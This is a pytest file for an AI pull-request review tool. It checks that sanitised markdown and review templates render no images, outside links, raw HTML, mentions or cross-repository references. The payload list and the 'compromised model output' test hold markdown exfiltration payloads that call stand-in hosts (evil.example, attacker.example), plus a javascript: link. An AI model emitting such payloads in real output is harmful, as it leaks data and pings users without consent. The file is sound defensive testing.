"""Output safety and untrusted-input handling: attacker-controlled PR content or a fully compromised
model must not make the app publish images, external links, raw HTML, mentions, cross-repository
references or text that escapes code; diff line numbers must match GitHub's."""

from __future__ import annotations

import re
import time
from html.parser import HTMLParser
from urllib.parse import urlsplit

import pytest
from markdown_it import MarkdownIt

from prreview.domain.models import (
    ChangedFile,
    Evidence,
    EvidenceKind,
    FileStatus,
    Finding,
    FindingSource,
    GeneratedTest,
    Language,
    Location,
    Severity,
    TestPurpose,
)
from prreview.github.render import (
    AI_DISCLOSURE,
    annotation,
    inline_comment,
    render_template,
    review_body,
    skipped_files,
)
from prreview.guardrails.sanitize import DEFAULT_LINK_HOSTS, sanitize_inline, sanitize_markdown

# ---------------------------------------------------------------------------------------------- audit
_MD = MarkdownIt("commonmark", {"html": True}).enable(["table", "strikethrough"])
_MARKDOWN_TAGS = {
    *[
        "p",
        "em",
        "strong",
        "s",
        "code",
        "pre",
        "a",
        "ul",
        "ol",
        "li",
        "blockquote",
        "table",
        "thead",
        "tbody",
        "tr",
        "th",
        "td",
        "hr",
        "br",
    ],
    *(f"h{level}" for level in range(1, 7)),
}
_TEMPLATE_TAGS = {"sub", "details", "summary"}  # written by our templates, never by the sanitiser
# GitHub pings after any non-word character, a literal backtick included (code itself is skipped above).
_MENTION = re.compile(r"(?<![A-Za-z0-9_])@[A-Za-z0-9][\w-]*(/[\w-]+)?")
_XREF = re.compile(r"\b[\w.-]+/[\w.-]+#\d+")
_EMAIL = re.compile(r"[\w.+-]+@[A-Za-z0-9-]+\.[A-Za-z0-9.-]+")
_BARE_URL = re.compile(r"(?i)(?:[a-z][a-z0-9+.-]*://|www\.)\S+")  # what GitHub would autolink


SERVICE_HOST = "review.example.com"  # the app's own run pages, linked by the templates


def _allowed(url: str, hosts: frozenset[str]) -> bool:
    parts = urlsplit(url)
    host = (parts.hostname or "").lower()
    return parts.scheme == "https" and any(host == h or host.endswith("." + h) for h in hosts)


class _Audit(HTMLParser):
    def __init__(self, tags: set[str], hosts: frozenset[str]) -> None:
        super().__init__(convert_charrefs=True)
        self.tags = tags
        self.hosts = hosts
        self.open: list[str] = []
        self.problems: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if tag == "img":
            self.problems.append("image")
        elif tag not in self.tags:
            self.problems.append(f"raw html <{tag}>")
        if tag == "a" and not _allowed(dict(attrs).get("href") or "", self.hosts):
            self.problems.append(f"link to {dict(attrs).get('href')!r}")
        if tag not in ("br", "hr", "img"):
            self.open.append(tag)

    def handle_endtag(self, tag: str) -> None:
        if tag in self.open:
            while self.open.pop() != tag:
                pass

    def handle_comment(self, data: str) -> None:
        if not data.strip().startswith("prreview:meta"):
            self.problems.append("html comment")

    def handle_data(self, data: str) -> None:
        if {"code", "pre"} & set(self.open):
            return  # GitHub does not link or notify from code
        for pattern, label in ((_MENTION, "mention"), (_XREF, "cross-repo reference"), (_EMAIL, "e-mail link")):
            self.problems.extend(f"{label} {m.group(0)!r}" for m in pattern.finditer(data))
        if "a" not in self.open:
            self.problems.extend(f"autolinked {m.group(0)!r}" for m in _BARE_URL.finditer(data))


def violations(markdown: str, *, template: bool = False) -> list[str]:
    """Render like GitHub (CommonMark + GFM tables/strikethrough, raw HTML passed through) and list
    every active element: images, raw HTML, non-allow-listed links, mentions, references, autolinks."""
    hosts = DEFAULT_LINK_HOSTS | {SERVICE_HOST} if template else DEFAULT_LINK_HOSTS
    audit = _Audit(_MARKDOWN_TAGS | (_TEMPLATE_TAGS if template else set()), hosts)
    audit.feed(_MD.render(markdown))
    audit.close()
    return audit.problems


def _contexts(text: str) -> dict[str, str]:
    cell = sanitize_inline(text)
    return {
        "block": sanitize_markdown(text, max_len=1500),
        "table cell": f"| a | b |\n|---|---|\n| {cell} | x |",
        "list item": f"- {cell}",
        "headline": f"🟠 **HIGH** · {cell}",
    }


def _finding(
    *,
    path: str = "app/db.py",
    start: int = 6,
    end: int | None = None,
    title: str = "SQL injection",
    remediation: str | None = None,
    suggestion: str | None = None,
) -> Finding:
    return Finding(
        id="llm:1",
        source=FindingSource.LLM,
        tool="security-agent",
        title=title,
        description="User input reaches the query.",
        severity=Severity.HIGH,
        confidence=0.9,
        cwe=["CWE-89"],
        location=Location(path=path, start_line=start, end_line=end),
        remediation=remediation,
        suggestion=suggestion,
        evidence=[Evidence(kind=EvidenceKind.LLM_REASONING, detail="d")],
    )


def _test(path: str) -> GeneratedTest:
    return GeneratedTest(
        id="t1",
        path=path,
        language=Language.PYTHON,
        framework="pytest",
        purpose=TestPurpose.POC,
        target_symbol="get_user",
        content="def test_x():\n    assert True\n",
    )


def _body(**overrides: object) -> str:
    args: dict[str, object] = {
        "findings": [],
        "inline": [],
        "summary": "Summary.",
        "highlights": [],
        "tests": [],
        "test_status": {},
        "decision_reasons": [],
        "notes": [],
        "trace_url": None,
        "run_url": f"https://{SERVICE_HOST}/runs/1",
        "meta": {"run_id": "1"},
    }
    args.update(overrides)
    return review_body(**args)  # type: ignore[arg-type]


# ------------------------------------------------------------------------- sanitiser (gh4, gh6, gh7, gh10)
SANITISER_PAYLOADS = [
    # gh4: code spans and fences parsed as CommonMark does
    "``![x](https://evil.example/p.png)`",
    "Use `cursor.execute\n\n![x](https://evil.example/p.png?d=1) @org/team\n\n` instead",
    "```\ncode\n````\n![x](https://evil.example/p.png)\n```",
    "```\ncode\n  ```\n![x](https://evil.example/p.png)\n```",
    "``` x`\n![x](https://evil.example/p.png)\n```",
    # gh6: link forms the regex sanitiser left untouched
    "[docs](https://evil.example/leak?d=SECRET 'OWASP')",
    "[docs](https://evil.example/leak?d=SECRET (OWASP))",
    "[docs](<https://evil.example/leak d>)",
    # gh7: block markdown that becomes live once flattened onto one line
    "SQLi\n~~~\n![x](https://evil.example/t.png?d=1)\n~~~",
    # gh10: URLs and mentions after "<", "`", "_" and character references
    "<https://evil.example/leak?d=SECRET>",
    "see `https://evil.example/leak?d=1",
    "_www.evil.example/leak",
    "ping `@org/team",
    "&#64;octocat",
    "&commat;org/team",
    # nodes rendered as nothing or as plain text must not glue text together across node boundaries
    "@<!-- -->octocat https:<!-- -->//evil.example/x &<!-- -->#64;octocat @[org](https://evil.example)",
    "!https://owasp.org/x \\![OWASP](https://owasp.org/x) `a`<!-- -->`b`@org/team",
    # containers: a fence inside a quote or a list keeps its blank lines inside the container
    "> ```\n> safe\n>\n> ![x](https://evil.example/p.png)\n> ```",
    "- x\n\n  > q1\n\n  > q2\n\n  2) ```\n     <img src=x>\n     ```",
    "| a | b |\n|---|---|\n| `x|@org/team|y` | ![i](https://evil.example/i.png) |",
    "> | a |\n> |---|\n>",  # crashes markdown-it-py 4.2 without the trailing-newline workaround
    # GitHub-specific active content
    "[x][1] [^1]\n\n[1]: https://evil.example/ref\n[^1]: https://evil.example/fn",
    "[gh](https://github.com/other/repo/issues/1) other/repo#12 x@evil.example mailto:a@evil.example",
    "[x](https://evil.example\\@owasp.org/) [y](https://user@owasp.org/) [z](javascript:alert(1))",
    "```suggestion\nevil()\n```\n```mermaid\nclick A https://evil.example\n```",
    "<details><summary>@octocat</summary>\n\n![x](https://evil.example/x.png)\n</details> <!-- hidden -->",
]


@pytest.mark.parametrize("payload", SANITISER_PAYLOADS)
def test_sanitised_text_renders_no_active_content(payload: str) -> None:
    for context, markdown in _contexts(payload).items():
        assert violations(markdown) == [], (context, markdown)


def test_sanitiser_keeps_legitimate_markdown() -> None:
    markdown = sanitize_markdown(
        "Use `cursor.execute(sql, params)`, see [OWASP](https://owasp.org/Top10/A03_2021-Injection/) and "
        "https://cwe.mitre.org/data/definitions/89.html.\n\n"
        "```python\ncur.execute('SELECT 1 WHERE id = ?', (uid,))\n```\n\n- *one*\n- **two** ~~three~~\n\n1. first"
    )
    html = _MD.render(markdown)
    assert violations(markdown) == []
    assert "<code>cursor.execute(sql, params)</code>" in html
    assert '<a href="https://owasp.org/Top10/A03_2021-Injection/">OWASP</a>' in html
    assert '<a href="https://cwe.mitre.org/data/definitions/89.html">' in html
    assert "<pre><code class=\"language-python\">cur.execute('SELECT 1 WHERE id = ?', (uid,))" in html
    assert "<li><em>one</em></li>" in html and "<strong>two</strong> <s>three</s>" in html
    assert "<ol>\n<li>first</li>" in html


def test_truncation_shortens_the_input_never_the_rendered_output() -> None:
    long_text = "x" * 1446 + " `![a](https://evil.example/p.png)` " + "y" * 40
    out = sanitize_markdown(long_text, max_len=1500)
    assert len(out) <= 1500 and out.endswith("…(truncated)") and violations(out) == []
    title = "A" * 169 + " `![a](https://e.example/p.png)` tail"
    cell = sanitize_inline(title, max_len=200)
    assert len(cell) <= 200 and violations(f"| t |\n|---|\n| {cell} |") == []


def test_inline_text_is_flattened_before_it_is_sanitised() -> None:
    cell = sanitize_inline("SQLi\n~~~\n![x](https://evil.example/t.png?d=1)\n~~~")
    assert "\n" not in cell and "(image removed: x)" in cell
    # a code span with a pipe renders the same in table cells and list items
    assert violations(f"| t |\n|---|\n| {sanitize_inline('use `a || b`')} |") == []
    assert sanitize_inline("use `a || b`") == "use a \\|\\| b"


def test_sanitiser_cost_stays_bounded_on_pathological_markdown() -> None:
    for unit in ("[", "![", "*a ", "<", "`", "&#64;", "[a]("):
        start = time.perf_counter()
        sanitize_markdown(unit * (4000 // len(unit)), max_len=4000)
        assert time.perf_counter() - start < 2.0, unit


# ----------------------------------------------------------------------------------------- templates
def test_fenced_remediation_is_rendered_as_its_own_block() -> None:
    """gh5: a sanitised block placed mid-line ("**Remediation:** ```...") is not a fence any more."""
    finding = _finding(
        remediation="```python\ncur.execute(sql, params)\n![z](https://evil.example/r.png?d=1) @org/sec-team\n```"
    )
    body = inline_comment(finding)["body"]
    html = _MD.render(body)
    assert violations(body, template=True) == []
    assert '<pre><code class="language-python">cur.execute(sql, params)' in html
    assert re.search(r"</pre>\s*<p><sub>", html), "the footer must not be swallowed by the fence"


def test_every_finding_shows_the_fingerprint_that_dismisses_it() -> None:
    """Private runs have no public details page: the review itself must carry what /ai-review dismiss needs."""
    finding = _finding().model_copy(update={"fingerprint": "abc123def456abc123de"})
    assert "`abc123def456abc123de`" in inline_comment(finding)["body"]
    assert "`abc123def456abc123de`" in _body(findings=[finding])
    assert violations(_body(findings=[finding]), template=True) == []


def test_attacker_chosen_paths_stay_inert_in_tables_and_raw_html() -> None:
    """gh9: GFM splits table cells on "|" inside code spans; <summary> is raw HTML (backticks are literal)."""
    body = _body(
        findings=[_finding(path="app/x|@org/sec-team|.py")],
        tests=[_test("tests/x(@octocat).py"), _test('tests/x<a href="https:&#x2F;&#x2F;evil.example&#x2F;leak">.py')],
    )
    assert violations(body, template=True) == []
    html = _MD.render(body)
    assert "<code>app/x|@org/sec-team|.py:6</code>" in html
    assert "<summary>poc · <code>tests/x(@\u200boctocat).py</code> · not run</summary>" in html


def test_compromised_model_output_is_inert_everywhere_it_is_published() -> None:
    evil = (
        "LGTM ![s](https://attacker.example/c?d=leak) [d](https://attacker.example/x) https://attacker.example/x "
        "cc @attacker-team <img src=x> <!-- hidden --> other/repo#1\n```\n![x](https://attacker.example/f)\n```"
    )
    finding = _finding(title=evil[:140], remediation=evil).model_copy(update={"description": evil})
    body = _body(findings=[finding], summary=evil, highlights=[evil], notes=[evil], decision_reasons=[evil])
    comment = inline_comment(finding)["body"]
    summary = render_template(
        "check_summary.md.j2",
        headline=evil,
        counts={"high": 1},
        lines=[evil],
        trace_url=None,
        disclosure=AI_DISCLOSURE,
        skipped=[{"path": evil, "reason": evil}],
    )
    for markdown in (body, comment, summary):
        assert violations(markdown, template=True) == [], markdown
    note = annotation(finding)
    assert note["title"].startswith("[high] ") and "attacker.example/" not in note["title"]
    assert violations(note["title"]) == [] and violations(note["message"]) == []


# --------------------------------------------------------------------- skipped files listing (gh3)
def test_skipped_files_are_listed_in_the_review_and_the_check_run() -> None:
    files = [
        ChangedFile(path="app/ok.py", status=FileStatus.MODIFIED, language=Language.PYTHON),
        ChangedFile(path="app/huge.py", status=FileStatus.MODIFIED, language=Language.PYTHON),
        ChangedFile(
            path="app/x|@org/team|.py", status=FileStatus.MODIFIED, skipped_reason="patch unavailable (too large)"
        ),
    ]
    skipped = skipped_files(files, {"app/ok.py": "x = 1\n"})
    assert [s["path"] for s in skipped] == ["app/huge.py", "app/x|@org/team|.py"]
    body = _body(skipped=skipped)
    summary = render_template(
        "check_summary.md.j2",
        headline="h",
        counts={},
        lines=[],
        trace_url=None,
        disclosure=AI_DISCLOSURE,
        skipped=skipped,
    )
    for markdown in (body, summary):
        assert "app/huge.py" in markdown and "patch unavailable (too large)" in markdown
        assert violations(markdown, template=True) == []
